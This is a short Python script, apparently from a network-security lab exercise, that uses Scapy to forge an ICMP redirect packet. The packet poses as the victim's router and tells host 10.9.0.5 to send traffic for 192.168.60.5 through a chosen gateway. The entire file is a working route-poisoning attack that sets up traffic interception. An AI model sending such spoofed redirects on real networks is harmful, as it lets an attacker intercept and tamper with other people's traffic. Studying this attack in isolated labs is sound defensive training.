#!/usr/bin/python3
from scapy.all import *

# IP header for the spoofed ICMP redirect message
ip = IP(src="192.168.60.11", dst="10.9.0.5")

# ICMP header for the redirect message
icmp = ICMP(type=5, code=1)
icmp.gw = "203.0.113.1"  # Example remote IP address

# Enclosed IP packet that triggers the redirect message
ip2 = IP(src="10.9.0.5", dst="192.168.60.5")

# Send the spoofed packet
send(ip/icmp/ip2/ICMP())

print("Spoofed ICMP redirect packet sent successfully.")
